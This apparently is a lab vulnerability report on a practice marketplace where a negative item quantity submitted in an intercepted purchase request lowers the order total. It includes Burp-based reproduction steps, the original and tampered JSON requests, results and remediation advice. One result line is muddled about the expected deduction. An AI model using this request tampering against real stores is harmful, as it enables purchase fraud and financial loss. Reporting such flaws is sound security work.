## Title
An attacker can buy marketplace articles for lower prices as it allows for negative quantity values leading to business loss

## Description
**Affected URL:** https://marketplace.pwnedbox.site/

The bulk purchase functionality does not properly validate item quantities submitted to the server. By modifying the quantity of an article to a negative value in the purchase request, an attacker can manipulate the order total.

The application accepted a quantity of `-1` for the 1500 Words article and successfully processed the order, reducing the total from $230 to $30.

## Steps to Reproduce
1. Log in to https://marketplace.pwnedbox.site/ and add two articles to the order.
2. Proceed to the order review page.
3. Intercept the `POST /index.php?action=purchases-bulk` request using Burp Suite.
4. Change the `article_1500` quantity from `1` to `-1`.
5. Forward the request and observe the resulting order and wallet deduction.

## POC (Proof of Concept)
**Lab Address:** https://marketplace.pwnedbox.site/

**HTTP Method:** POST

**Affected Endpoint:** `/index.php?action=purchases-bulk`

**Vulnerable Parameter:** `items.article_1500`

**Original Request:**
```json
{
  "items": {
    "article_2000": 1,
    "article_1500": 1
  }
}
```

**Modified Request:**
```json
{
  "items": {
    "article_2000": 1,
    "article_1500": -1
  }
}
```

**Observed Result:**
- Original order total: $230.00
- Modified quantity: `-1` for the 1500 Words article.
- The order was successfully placed.
- The 1500 Words article was recorded at -$100.00.
- Final amount deducted: $30.00.
- Wallet balance increased from the expected $70 deduction to only $30 deducted, leaving $270.

**Screenshot Evidence:**
1. Order review page and Burp Suite request showing the negative quantity.
<img width="1919" height="974" alt="image" src="https://github.com/user-attachments/assets/49939d0b-57c1-49d2-80a6-6e56d087690a" />

2. Order confirmation showing the negative article quantity and $30 total charged.
<img width="1919" height="977" alt="image" src="https://github.com/user-attachments/assets/7e35dda9-34b7-4c9c-a5be-750a3c09ab30" />


## Impact
An attacker can manipulate marketplace purchases by submitting negative quantities, resulting in incorrect order totals and financial losses.

- Unauthorized reduction of purchase amounts.
- Financial loss to the marketplace.
- Manipulation of order and transaction records.
- Potential abuse of wallet-based purchasing functionality.

## Remediation
1. Implement strict server-side validation to reject zero and negative quantities.
2. Accept only positive integer quantities within defined limits.
3. Calculate all item totals and final order amounts on the server.
4. Retrieve article prices from the database rather than trusting client-submitted values.
5. Reject invalid purchase requests before creating orders or deducting wallet balances.
